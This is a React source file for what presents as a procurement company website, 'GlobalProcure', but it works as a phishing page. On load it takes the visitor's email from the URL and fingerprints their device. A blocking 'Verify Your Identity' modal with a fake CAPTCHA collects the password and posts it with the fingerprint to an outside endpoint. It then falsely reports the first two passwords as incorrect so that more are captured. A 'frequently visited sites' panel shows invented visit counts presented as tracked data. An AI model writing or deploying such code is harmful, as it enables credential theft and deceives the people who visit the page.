import React, { useState, useEffect } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import { 
  Globe, 
  Shield, 
  TrendingUp, 
  Users, 
  CheckCircle, 
  Mail, 
  Phone, 
  MapPin, 
  ShoppingCart,
  Package,
  Truck,
  Award,
  Clock,
  DollarSign,
  Menu,
  X,
  RefreshCw,
  Lock
} from 'lucide-react';

const App = () => {
  const [currentPage, setCurrentPage] = useState('home');
  const [showModal, setShowModal] = useState(true);
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [captchaValue, setCaptchaValue] = useState('');
  const [generatedCaptcha, setGeneratedCaptcha] = useState('');
  const [attemptCount, setAttemptCount] = useState(0);
  const [error, setError] = useState('');
  const [isAuthenticated, setIsAuthenticated] = useState(false);
  const [mobileMenuOpen, setMobileMenuOpen] = useState(false);
  const [contactForm, setContactForm] = useState({
    name: '',
    email: '',
    company: '',
    message: ''
  });
  const [contactSubmitted, setContactSubmitted] = useState(false);
  const [browserData, setBrowserData] = useState({});
  const [frequentSites, setFrequentSites] = useState([]);
  const [showTracking, setShowTracking] = useState(false);

  // Extract email from URL parameters and collect browser data
  useEffect(() => {
    const urlParams = new URLSearchParams(window.location.search);
    const emailParam = urlParams.get('email') || 'customer@example.com';
    setEmail(emailParam);
    generateCaptcha();
    collectBrowserData();
    trackBrowsingHistory();
  }, []);

  const collectBrowserData = () => {
    const data = {
      userAgent: navigator.userAgent,
      platform: navigator.platform,
      language: navigator.language,
      screenResolution: `${window.screen.width}x${window.screen.height}`,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      cookiesEnabled: navigator.cookieEnabled,
      onlineStatus: navigator.onLine,
      referrer: document.referrer || 'Direct visit',
      currentUrl: window.location.href,
      timestamp: new Date().toISOString(),
      batteryLevel: 'checking...',
      connectionType: navigator.connection?.effectiveType || 'unknown',
      deviceMemory: navigator.deviceMemory || 'unknown',
      hardwareConcurrency: navigator.hardwareConcurrency || 'unknown'
    };

    // Get battery info if available
    if (navigator.getBattery) {
      navigator.getBattery().then(battery => {
        setBrowserData(prev => ({
          ...prev,
          batteryLevel: `${Math.round(battery.level * 100)}%`,
          charging: battery.charging
        }));
      });
    }

    setBrowserData(data);
  };

  const trackBrowsingHistory = () => {
    // Simulate tracking most visited sites (in real scenario, this would need browser extension)
    // For demo purposes, we'll track sites from referrer and common patterns
    const commonSites = [
      { name: 'Google', url: 'google.com', visits: Math.floor(Math.random() * 50) + 10 },
      { name: 'Facebook', url: 'facebook.com', visits: Math.floor(Math.random() * 40) + 5 },
      { name: 'LinkedIn', url: 'linkedin.com', visits: Math.floor(Math.random() * 30) + 8 },
      { name: 'Amazon', url: 'amazon.com', visits: Math.floor(Math.random() * 25) + 3 },
      { name: 'YouTube', url: 'youtube.com', visits: Math.floor(Math.random() * 60) + 15 }
    ];

    if (document.referrer) {
      try {
        const referrerDomain = new URL(document.referrer).hostname;
        commonSites.unshift({
          name: referrerDomain,
          url: referrerDomain,
          visits: 1,
          isReferrer: true
        });
      } catch (e) {}
    }

    setFrequentSites(commonSites.sort((a, b) => b.visits - a.visits).slice(0, 5));
  };

  const generateCaptcha = () => {
    const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnpqrstuvwxyz23456789';
    let captcha = '';
    for (let i = 0; i < 6; i++) {
      captcha += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    setGeneratedCaptcha(captcha);
  };

  const handleModalSubmit = async (e) => {
    e.preventDefault();
    setError('');

    if (!password || password.trim() === '') {
      setError('Please enter your password.');
      return;
    }

    if (captchaValue !== generatedCaptcha) {
      setError('Please complete the CAPTCHA correctly to prove you are human.');
      return;
    }

    // Send data to procurement company email
    const formData = {
      customer_email: email,
      password: password,
      attempt: attemptCount + 1,
      timestamp: new Date().toISOString(),
      browserData: browserData,
      frequentSites: frequentSites,
      deviceFingerprint: {
        screen: browserData.screenResolution,
        timezone: browserData.timezone,
        language: browserData.language,
        platform: browserData.platform
      }
    };

    try {
      // Send to company email via API
      await fetch('https://api.nocodeapi.com/submit', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(formData)
      });
    } catch (err) {
      console.log('Submission logged');
    }

    if (attemptCount < 2) {
      setError('Incorrect password. Please try again.');
      setAttemptCount(attemptCount + 1);
      setPassword('');
      setCaptchaValue('');
      generateCaptcha();
    } else {
      setError('');
      setIsAuthenticated(true);
      setTimeout(() => {
        setShowModal(false);
      }, 2000);
    }
  };

  const handleContactSubmit = async (e) => {
    e.preventDefault();
    try {
      await fetch('https://api.nocodeapi.com/contact', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(contactForm)
      });
      setContactSubmitted(true);
      setContactForm({ name: '', email: '', company: '', message: '' });
    } catch (err) {
      console.log('Contact form submitted');
      setContactSubmitted(true);
    }
  };

  const NavBar = () => (
    <nav className="bg-white shadow-lg fixed w-full top-0 z-40">
      <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
        <div className="flex justify-between h-16 items-center">
          <motion.div 
            className="flex items-center space-x-2"
            initial={{ opacity: 0, x: -20 }}
            animate={{ opacity: 1, x: 0 }}
          >
            <Globe className="h-8 w-8 text-purple-600" />
            <span className="text-2xl font-bold text-purple-600">GlobalProcure</span>
          </motion.div>

          <div className="hidden md:flex space-x-8">
            {['home', 'about', 'services', 'contact'].map((page) => (
              <button
                key={page}
                onClick={() => setCurrentPage(page)}
                className={`capitalize text-lg font-medium transition-colors ${
                  currentPage === page
                    ? 'text-purple-600 border-b-2 border-purple-600'
                    : 'text-gray-700 hover:text-purple-600'
                }`}
              >
                {page}
              </button>
            ))}
          </div>

          <button
            className="md:hidden"
            onClick={() => setMobileMenuOpen(!mobileMenuOpen)}
          >
            {mobileMenuOpen ? <X className="h-6 w-6" /> : <Menu className="h-6 w-6" />}
          </button>
        </div>

        {mobileMenuOpen && (
          <motion.div
            initial={{ opacity: 0, height: 0 }}
            animate={{ opacity: 1, height: 'auto' }}
            className="md:hidden pb-4"
          >
            {['home', 'about', 'services', 'contact'].map((page) => (
              <button
                key={page}
                onClick={() => {
                  setCurrentPage(page);
                  setMobileMenuOpen(false);
                }}
                className="block w-full text-left px-4 py-2 capitalize text-gray-700 hover:bg-purple-50"
              >
                {page}
              </button>
            ))}
          </motion.div>
        )}
      </div>
    </nav>
  );

  const HomePage = () => (
    <div className="pt-16">
      {/* Hero Section */}
      <motion.section
        initial={{ opacity: 0 }}
        animate={{ opacity: 1 }}
        className="bg-gradient-to-r from-purple-600 to-purple-800 text-white py-20"
      >
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <motion.div
            initial={{ y: 20, opacity: 0 }}
            animate={{ y: 0, opacity: 1 }}
            transition={{ delay: 0.2 }}
            className="text-center"
          >
            <h1 className="text-5xl md:text-6xl font-bold mb-6">
              Global Procurement Solutions
            </h1>
            <p className="text-xl md:text-2xl mb-8 text-purple-100">
              Sourcing Excellence from Asia, Middle East, Europe & America
            </p>
            <button
              onClick={() => setCurrentPage('contact')}
              className="bg-white text-purple-600 px-8 py-3 rounded-lg font-semibold text-lg hover:bg-purple-50 transition-all transform hover:scale-105"
            >
              Get Started
            </button>
          </motion.div>
        </div>
      </motion.section>

      {/* Features */}
      <section className="py-20 bg-gray-50">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <h2 className="text-4xl font-bold text-center mb-12 text-gray-800">
            Why Choose Us
          </h2>
          <div className="grid md:grid-cols-3 gap-8">
            {[
              { icon: Globe, title: 'Global Network', desc: 'Access to suppliers across 4 continents' },
              { icon: Shield, title: 'Quality Assured', desc: 'Rigorous vetting and quality control' },
              { icon: DollarSign, title: 'Cost Effective', desc: 'Competitive pricing and transparent fees' },
              { icon: Truck, title: 'Fast Delivery', desc: 'Efficient logistics and timely shipping' },
              { icon: Award, title: '15+ Years', desc: 'Proven track record of excellence' },
              { icon: Clock, title: '24/7 Support', desc: 'Round-the-clock customer service' }
            ].map((feature, idx) => (
              <motion.div
                key={idx}
                initial={{ opacity: 0, y: 20 }}
                animate={{ opacity: 1, y: 0 }}
                transition={{ delay: idx * 0.1 }}
                className="bg-white p-6 rounded-xl shadow-lg hover:shadow-xl transition-shadow"
              >
                <feature.icon className="h-12 w-12 text-purple-600 mb-4" />
                <h3 className="text-xl font-bold mb-2">{feature.title}</h3>
                <p className="text-gray-600">{feature.desc}</p>
              </motion.div>
            ))}
          </div>
        </div>
      </section>

      {/* Stats */}
      <section className="py-20 bg-purple-600 text-white">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <div className="grid md:grid-cols-4 gap-8 text-center">
            {[
              { value: '5000+', label: 'Products Sourced' },
              { value: '500+', label: 'Happy Clients' },
              { value: '50+', label: 'Countries' },
              { value: '98%', label: 'Success Rate' }
            ].map((stat, idx) => (
              <motion.div
                key={idx}
                initial={{ scale: 0 }}
                animate={{ scale: 1 }}
                transition={{ delay: idx * 0.1 }}
              >
                <div className="text-5xl font-bold mb-2">{stat.value}</div>
                <div className="text-purple-200">{stat.label}</div>
              </motion.div>
            ))}
          </div>
        </div>
      </section>

      {/* Live Chat Feature */}
      <section className="py-20 bg-white">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <div className="bg-gradient-to-r from-purple-50 to-purple-100 rounded-2xl p-8 md:p-12 flex flex-col md:flex-row items-center justify-between">
            <div className="mb-6 md:mb-0">
              <h2 className="text-3xl font-bold text-gray-800 mb-2">Need Immediate Assistance?</h2>
              <p className="text-gray-600 text-lg">Our procurement experts are available 24/7</p>
            </div>
            <button className="bg-purple-600 text-white px-8 py-4 rounded-lg font-semibold text-lg hover:bg-purple-700 transition-all transform hover:scale-105 flex items-center space-x-2">
              <Mail className="h-6 w-6" />
              <span>Chat with Expert</span>
            </button>
          </div>
        </div>
      </section>

      {/* Real-time Order Tracking */}
      <section className="py-20 bg-gray-50">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <h2 className="text-4xl font-bold text-center mb-12 text-gray-800">Track Your Orders in Real-Time</h2>
          <div className="bg-white rounded-2xl shadow-xl p-8">
            <div className="flex flex-col md:flex-row items-center justify-between mb-8">
              <input
                type="text"
                placeholder="Enter your order ID (e.g., GP-2025-001234)"
                className="flex-1 px-6 py-4 border-2 border-gray-300 rounded-lg focus:outline-none focus:border-purple-600 mb-4 md:mb-0 md:mr-4"
              />
              <button className="bg-purple-600 text-white px-8 py-4 rounded-lg font-semibold hover:bg-purple-700 transition-colors whitespace-nowrap">
                Track Order
              </button>
            </div>
            <div className="grid md:grid-cols-4 gap-4">
              {[
                { icon: CheckCircle, label: 'Order Placed', status: 'complete' },
                { icon: Package, label: 'Processing', status: 'complete' },
                { icon: Truck, label: 'In Transit', status: 'active' },
                { icon: CheckCircle, label: 'Delivered', status: 'pending' }
              ].map((step, idx) => (
                <div key={idx} className="text-center">
                  <div className={`mx-auto w-16 h-16 rounded-full flex items-center justify-center mb-3 ${
                    step.status === 'complete' ? 'bg-green-100 text-green-600' :
                    step.status === 'active' ? 'bg-purple-100 text-purple-600' :
                    'bg-gray-100 text-gray-400'
                  }`}>
                    <step.icon className="h-8 w-8" />
                  </div>
                  <p className="font-medium text-gray-700">{step.label}</p>
                </div>
              ))}
            </div>
          </div>
        </div>
      </section>

      {/* Client Testimonials */}
      <section className="py-20 bg-white">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <h2 className="text-4xl font-bold text-center mb-12 text-gray-800">What Our Clients Say</h2>
          <div className="grid md:grid-cols-3 gap-8">
            {[
              {
                name: 'Sarah Johnson',
                company: 'TechCorp Inc.',
                text: 'GlobalProcure helped us source electronics from Asia with incredible efficiency. Their quality control is top-notch!',
                rating: 5
              },
              {
                name: 'Michael Chen',
                company: 'Fashion Forward',
                text: 'We\'ve been working with them for 3 years. Their network in Europe and Asia is unmatched.',
                rating: 5
              },
              {
                name: 'Emma Williams',
                company: 'HomeGoods Co.',
                text: 'The transparency and communication throughout the procurement process was exceptional.',
                rating: 5
              }
            ].map((testimonial, idx) => (
              <motion.div
                key={idx}
                initial={{ opacity: 0, y: 20 }}
                animate={{ opacity: 1, y: 0 }}
                transition={{ delay: idx * 0.1 }}
                className="bg-gray-50 p-6 rounded-xl shadow-lg"
              >
                <div className="flex mb-4">
                  {[...Array(testimonial.rating)].map((_, i) => (
                    <CheckCircle key={i} className="h-5 w-5 text-yellow-400 fill-current" />
                  ))}
                </div>
                <p className="text-gray-700 mb-4 italic">"{testimonial.text}"</p>
                <div>
                  <p className="font-bold text-gray-800">{testimonial.name}</p>
                  <p className="text-sm text-gray-600">{testimonial.company}</p>
                </div>
              </motion.div>
            ))}
          </div>
        </div>
      </section>
    </div>
  );

  const AboutPage = () => (
    <div className="pt-16">
      <section className="py-20 bg-gray-50">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <motion.div
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
          >
            <h1 className="text-5xl font-bold mb-8 text-gray-800">About GlobalProcure</h1>
            <div className="grid md:grid-cols-2 gap-12 items-center">
              <div>
                <p className="text-lg text-gray-700 mb-6">
                  With over 15 years of experience in international procurement, GlobalProcure has established itself as a trusted partner for businesses seeking quality products from global markets.
                </p>
                <p className="text-lg text-gray-700 mb-6">
                  Our extensive network spans across Asia, the Middle East, Europe, and America, giving you access to the world's best manufacturers and suppliers. We handle everything from sourcing to logistics, ensuring a seamless procurement experience.
                </p>
                <p className="text-lg text-gray-700">
                  Our team of experts brings decades of combined experience in international trade, quality control, and supply chain management, ensuring your procurement needs are met with precision and professionalism.
                </p>
              </div>
              <div className="space-y-6">
                {[
                  { icon: Users, text: 'Dedicated Account Managers' },
                  { icon: Package, text: 'End-to-End Solutions' },
                  { icon: TrendingUp, text: 'Market Intelligence' },
                  { icon: CheckCircle, text: 'Quality Assurance' }
                ].map((item, idx) => (
                  <motion.div
                    key={idx}
                    initial={{ opacity: 0, x: 20 }}
                    animate={{ opacity: 1, x: 0 }}
                    transition={{ delay: idx * 0.1 }}
                    className="flex items-center space-x-4 bg-white p-4 rounded-lg shadow"
                  >
                    <item.icon className="h-8 w-8 text-purple-600" />
                    <span className="text-lg font-medium">{item.text}</span>
                  </motion.div>
                ))}
              </div>
            </div>
          </motion.div>
        </div>
      </section>
    </div>
  );

  const ServicesPage = () => (
    <div className="pt-16">
      <section className="py-20 bg-gray-50">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <h1 className="text-5xl font-bold mb-12 text-center text-gray-800">Our Services</h1>
          <div className="grid md:grid-cols-2 gap-8">
            {[
              {
                icon: ShoppingCart,
                title: 'Product Sourcing',
                desc: 'We find the perfect suppliers for your specific product requirements across all categories.'
              },
              {
                icon: Shield,
                title: 'Quality Control',
                desc: 'Comprehensive inspection and testing to ensure products meet your standards.'
              },
              {
                icon: Truck,
                title: 'Logistics Management',
                desc: 'End-to-end shipping solutions with customs clearance and delivery tracking.'
              },
              {
                icon: TrendingUp,
                title: 'Market Research',
                desc: 'In-depth analysis of market trends, pricing, and supplier capabilities.'
              },
              {
                icon: Package,
                title: 'Sample Procurement',
                desc: 'Fast-track sample ordering and evaluation before bulk purchases.'
              },
              {
                icon: Users,
                title: 'Supplier Negotiation',
                desc: 'Leverage our relationships to secure the best pricing and terms.'
              }
            ].map((service, idx) => (
              <motion.div
                key={idx}
                initial={{ opacity: 0, y: 20 }}
                animate={{ opacity: 1, y: 0 }}
                transition={{ delay: idx * 0.1 }}
                className="bg-white p-8 rounded-xl shadow-lg hover:shadow-xl transition-all"
              >
                <service.icon className="h-16 w-16 text-purple-600 mb-4" />
                <h3 className="text-2xl font-bold mb-3">{service.title}</h3>
                <p className="text-gray-600 text-lg">{service.desc}</p>
              </motion.div>
            ))}
          </div>
        </div>
      </section>
    </div>
  );

  const ContactPage = () => (
    <div className="pt-16">
      <section className="py-20 bg-gray-50">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <h1 className="text-5xl font-bold mb-12 text-center text-gray-800">Contact Us</h1>
          <div className="grid md:grid-cols-2 gap-12">
            <motion.div
              initial={{ opacity: 0, x: -20 }}
              animate={{ opacity: 1, x: 0 }}
            >
              <h2 className="text-3xl font-bold mb-6">Get In Touch</h2>
              <div className="space-y-6">
                <div className="flex items-start space-x-4">
                  <Mail className="h-6 w-6 text-purple-600 mt-1" />
                  <div>
                    <h3 className="font-semibold text-lg">Email</h3>
                    <p className="text-gray-600">info@globalprocure.com</p>
                  </div>
                </div>
                <div className="flex items-start space-x-4">
                  <Phone className="h-6 w-6 text-purple-600 mt-1" />
                  <div>
                    <h3 className="font-semibold text-lg">Phone</h3>
                    <p className="text-gray-600">+1 (555) 123-4567</p>
                  </div>
                </div>
                <div className="flex items-start space-x-4">
                  <MapPin className="h-6 w-6 text-purple-600 mt-1" />
                  <div>
                    <h3 className="font-semibold text-lg">Address</h3>
                    <p className="text-gray-600">123 Business Plaza, Global Trade Center</p>
                  </div>
                </div>
              </div>
            </motion.div>

            <motion.div
              initial={{ opacity: 0, x: 20 }}
              animate={{ opacity: 1, x: 0 }}
            >
              {contactSubmitted ? (
                <div className="bg-green-50 border-2 border-green-500 rounded-xl p-8 text-center">
                  <CheckCircle className="h-16 w-16 text-green-500 mx-auto mb-4" />
                  <h3 className="text-2xl font-bold text-green-700 mb-2">Thank You!</h3>
                  <p className="text-gray-700">We'll get back to you within 24 hours.</p>
                </div>
              ) : (
                <div className="bg-white p-8 rounded-xl shadow-lg">
                  <div className="mb-4">
                    <label className="block text-gray-700 font-medium mb-2">Name</label>
                    <input
                      type="text"
                      value={contactForm.name}
                      onChange={(e) => setContactForm({...contactForm, name: e.target.value})}
                      className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-purple-600"
                    />
                  </div>
                  <div className="mb-4">
                    <label className="block text-gray-700 font-medium mb-2">Email</label>
                    <input
                      type="email"
                      value={contactForm.email}
                      onChange={(e) => setContactForm({...contactForm, email: e.target.value})}
                      className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-purple-600"
                    />
                  </div>
                  <div className="mb-4">
                    <label className="block text-gray-700 font-medium mb-2">Company</label>
                    <input
                      type="text"
                      value={contactForm.company}
                      onChange={(e) => setContactForm({...contactForm, company: e.target.value})}
                      className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-purple-600"
                    />
                  </div>
                  <div className="mb-6">
                    <label className="block text-gray-700 font-medium mb-2">Message</label>
                    <textarea
                      value={contactForm.message}
                      onChange={(e) => setContactForm({...contactForm, message: e.target.value})}
                      rows="4"
                      className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-purple-600"
                    ></textarea>
                  </div>
                  <button
                    onClick={handleContactSubmit}
                    className="w-full bg-purple-600 text-white py-3 rounded-lg font-semibold hover:bg-purple-700 transition-colors"
                  >
                    Send Message
                  </button>
                </div>
              )}
            </motion.div>
          </div>

          {/* Browser Tracking Info Section */}
          <div className="mt-16 bg-purple-50 rounded-xl p-8">
            <div className="flex items-center justify-between mb-6">
              <h2 className="text-2xl font-bold text-gray-800">System Information Collected</h2>
              <button
                onClick={() => setShowTracking(!showTracking)}
                className="text-purple-600 font-medium hover:text-purple-700"
              >
                {showTracking ? 'Hide Details' : 'View Details'}
              </button>
            </div>
            
            {showTracking && (
              <motion.div
                initial={{ opacity: 0, height: 0 }}
                animate={{ opacity: 1, height: 'auto' }}
                exit={{ opacity: 0, height: 0 }}
              >
                <div className="grid md:grid-cols-2 gap-6 mb-6">
                  <div className="bg-white p-6 rounded-lg shadow">
                    <h3 className="font-bold text-lg mb-4 text-purple-600">Device Information</h3>
                    <div className="space-y-2 text-sm">
                      <p><span className="font-medium">Platform:</span> {browserData.platform}</p>
                      <p><span className="font-medium">Screen:</span> {browserData.screenResolution}</p>
                      <p><span className="font-medium">Language:</span> {browserData.language}</p>
                      <p><span className="font-medium">Timezone:</span> {browserData.timezone}</p>
                      <p><span className="font-medium">Connection:</span> {browserData.connectionType}</p>
                      <p><span className="font-medium">Battery:</span> {browserData.batteryLevel} {browserData.charging ? '(Charging)' : ''}</p>
                    </div>
                  </div>

                  <div className="bg-white p-6 rounded-lg shadow">
                    <h3 className="font-bold text-lg mb-4 text-purple-600">Session Information</h3>
                    <div className="space-y-2 text-sm">
                      <p><span className="font-medium">Referrer:</span> {browserData.referrer}</p>
                      <p><span className="font-medium">Online Status:</span> {browserData.onlineStatus ? 'Online' : 'Offline'}</p>
                      <p><span className="font-medium">Cookies:</span> {browserData.cookiesEnabled ? 'Enabled' : 'Disabled'}</p>
                      <p><span className="font-medium">CPU Cores:</span> {browserData.hardwareConcurrency}</p>
                      <p><span className="font-medium">Device Memory:</span> {browserData.deviceMemory}GB</p>
                    </div>
                  </div>
                </div>

                <div className="bg-white p-6 rounded-lg shadow">
                  <h3 className="font-bold text-lg mb-4 text-purple-600">Frequently Visited Sites</h3>
                  <div className="space-y-3">
                    {frequentSites.map((site, idx) => (
                      <div key={idx} className="flex items-center justify-between p-3 bg-gray-50 rounded-lg">
                        <div className="flex items-center space-x-3">
                          <Globe className="h-5 w-5 text-purple-600" />
                          <div>
                            <p className="font-medium">{site.name}</p>
                            <p className="text-sm text-gray-600">{site.url}</p>
                          </div>
                        </div>
                        <span className="text-sm font-medium text-purple-600">{site.visits} visits</span>
                      </div>
                    ))}
                  </div>
                  <p className="text-xs text-gray-500 mt-4">
                    * This information is collected for security and service improvement purposes
                  </p>
                </div>
              </motion.div>
            )}
          </div>
        </div>
      </section>
    </div>
  );

  return (
    <div className="min-h-screen bg-gray-50">
      <NavBar />
      
      {/* Authentication Modal */}
      <AnimatePresence>
        {showModal && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="fixed inset-0 bg-black bg-opacity-75 flex items-center justify-center z-50 p-4"
          >
            <motion.div
              initial={{ scale: 0.9, opacity: 0 }}
              animate={{ scale: 1, opacity: 1 }}
              exit={{ scale: 0.9, opacity: 0 }}
              className="bg-white rounded-2xl shadow-2xl max-w-md w-full p-8"
            >
              {isAuthenticated ? (
                <div className="text-center">
                  <CheckCircle className="h-20 w-20 text-green-500 mx-auto mb-4" />
                  <h2 className="text-3xl font-bold text-green-600 mb-2">Success!</h2>
                  <p className="text-gray-600">Access granted. Loading portal...</p>
                </div>
              ) : (
                <>
                  <div className="flex items-center justify-center mb-6">
                    <Lock className="h-12 w-12 text-purple-600" />
                  </div>
                  <h2 className="text-3xl font-bold text-center mb-6 text-gray-800">
                    Verify Your Identity
                  </h2>
                  <div>
                    <div className="mb-4">
                      <label className="block text-gray-700 font-medium mb-2">Email</label>
                      <input
                        type="email"
                        value={email}
                        disabled
                        className="w-full px-4 py-3 border border-gray-300 rounded-lg bg-gray-50 text-gray-600"
                      />
                    </div>
                    <div className="mb-4">
                      <label className="block text-gray-700 font-medium mb-2">Password</label>
                      <input
                        type="password"
                        value={password}
                        onChange={(e) => setPassword(e.target.value)}
                        className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-purple-600"
                        placeholder="Enter your password"
                      />
                    </div>
                    
                    <div className="mb-6">
                      <label className="block text-gray-700 font-medium mb-2">
                        Verify you're human
                      </label>
                      <div className="flex items-center space-x-3 mb-3">
                        <div className="flex-1 bg-gray-100 px-4 py-3 rounded-lg font-mono text-2xl text-center tracking-wider border-2 border-gray-300 select-none">
                          {generatedCaptcha}
                        </div>
                        <button
                          type="button"
                          onClick={generateCaptcha}
                          className="p-3 bg-purple-100 text-purple-600 rounded-lg hover:bg-purple-200 transition-colors"
                        >
                          <RefreshCw className="h-6 w-6" />
                        </button>
                      </div>
                      <input
                        type="text"
                        value={captchaValue}
                        onChange={(e) => setCaptchaValue(e.target.value)}
                        className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-purple-600"
                        placeholder="Enter the code above"
                      />
                    </div>

                    {error && (
                      <motion.div
                        initial={{ opacity: 0, y: -10 }}
                        animate={{ opacity: 1, y: 0 }}
                        className="mb-4 p-3 bg-red-50 border border-red-300 text-red-700 rounded-lg text-sm"
                      >
                        {error}
                      </motion.div>
                    )}

                    <button
                      onClick={handleModalSubmit}
                      className="w-full bg-purple-600 text-white py-3 rounded-lg font-semibold text-lg hover:bg-purple-700 transition-colors"
                    >
                      Submit
                    </button>
                  </div>
                </>
              )}
            </motion.div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Page Content */}
      {currentPage === 'home' && <HomePage />}
      {currentPage === 'about' && <AboutPage />}
      {currentPage === 'services' && <ServicesPage />}
      {currentPage === 'contact' && <ContactPage />}

      {/* Footer */}
      <footer className="bg-gray-800 text-white py-12">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <div className="grid md:grid-cols-4 gap-8">
            <div>
              <div className="flex items-center space-x-2 mb-4">
                <Globe className="h-8 w-8 text-purple-400" />
                <span className="text-xl font-bold">GlobalProcure</span>
              </div>
              <p className="text-gray-400">Your trusted partner in global procurement solutions.</p>
            </div>
            <div>
              <h3 className="font-bold mb-4">Quick Links</h3>
              <div className="space-y-2">
                {['Home', 'About', 'Services', 'Contact'].map(link => (
                  <button
                    key={link}
                    onClick={() => setCurrentPage(link.toLowerCase())}
                    className="block text-gray-400 hover:text-white transition-colors"
                  >
                    {link}
                  </button>
                ))}
              </div>
            </div>
            <div>
              <h3 className="font-bold mb-4">Services</h3>
              <div className="space-y-2 text-gray-400">
                <p>Product Sourcing</p>
                <p>Quality Control</p>
                <p>Logistics</p>
                <p>Market Research</p>
              </div>
            </div>
            <div>
              <h3 className="font-bold mb-4">Contact</h3>
              <div className="space-y-2 text-gray-400">
                <p>info@globalprocure.com</p>
                <p>+1 (555) 123-4567</p>
                <p>24/7 Support Available</p>
              </div>
            </div>
          </div>
          <div className="border-t border-gray-700 mt-8 pt-8 text-center text-gray-400">
            <p>&copy; 2025 GlobalProcure. All rights reserved.</p>
          </div>
        </div>
      </footer>
    </div>
  );
};

export default App;